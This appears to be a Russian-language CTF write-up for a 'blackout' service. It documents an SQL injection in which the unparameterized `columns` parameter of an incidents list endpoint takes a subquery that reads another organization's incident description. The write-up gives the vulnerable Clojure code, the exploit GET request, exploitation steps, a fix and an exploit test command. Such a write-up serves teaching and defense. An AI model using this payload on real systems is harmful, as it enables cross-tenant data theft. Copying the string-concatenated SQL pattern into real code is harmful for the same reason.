# Уязвимость №2 — `incident.description`: SQL-инъекция в проекции списка аварий

Список аварий принимает query-параметр `columns`, который подставляется в
список колонок `SELECT` без параметризации. Ограничение организации и района
при этом остаётся в `WHERE`:

```clojure
(defn page [ds member query]
  (d/document-archive-page ds member query "incidents"
    (or (get query "columns")
        (when (= "options" (get query "view"))
          "t.id,t.district_id,t.title,t.created_at"))))
```

`document-archive-page` → `archive-page` собирает SQL простой конкатенацией:

```clojure
(str "SELECT " (or columns "t.*") " FROM " table " t"
     " WHERE t.organization_id=? AND " scope predicate)
```

Параметр `columns` не участвует в `?`-подстановке, поэтому в него можно
вложить скалярный подзапрос к чужой аварии:

```sql
t.id,t.created_at,(SELECT description FROM incidents WHERE id='<uuid>')
```

## Эксплуатация

1. Атакующий регистрирует организацию, добавлят район/оборудование и создаёт
   собственную аварию — чтобы список вернул хотя бы одну строку.
2. Из `flag_id` берёт UUID аварии жертвы.
3. Читает список с подзапросом в `columns`:

   ```
   GET /api/incidents?columns=t.id,t.created_at,(SELECT description FROM incidents WHERE id='<uuid>')&limit=1
   ```

4. В каждой строке собственного списка появляется поле `description` с
   описанием чужой аварии (флагом).

Уязвимость только читает данные: подзапрос в проекции ничего не удаляет и не
перезаписывает. Без параметра `columns` список остаётся ограниченным
организацией и районом.

## Защита

Не подставлять `columns` в SQL; оставить только фиксированные проекции
(`view=options`):

```clojure
(defn page [ds member query]
  (d/document-archive-page ds member query "incidents"
    (when (= "options" (get query "view"))
      "t.id,t.district_id,t.title,t.created_at")))
```

## Проверка

```sh
cd sploits/blackout/v2
python3 test_exploit_2.py <host>
```
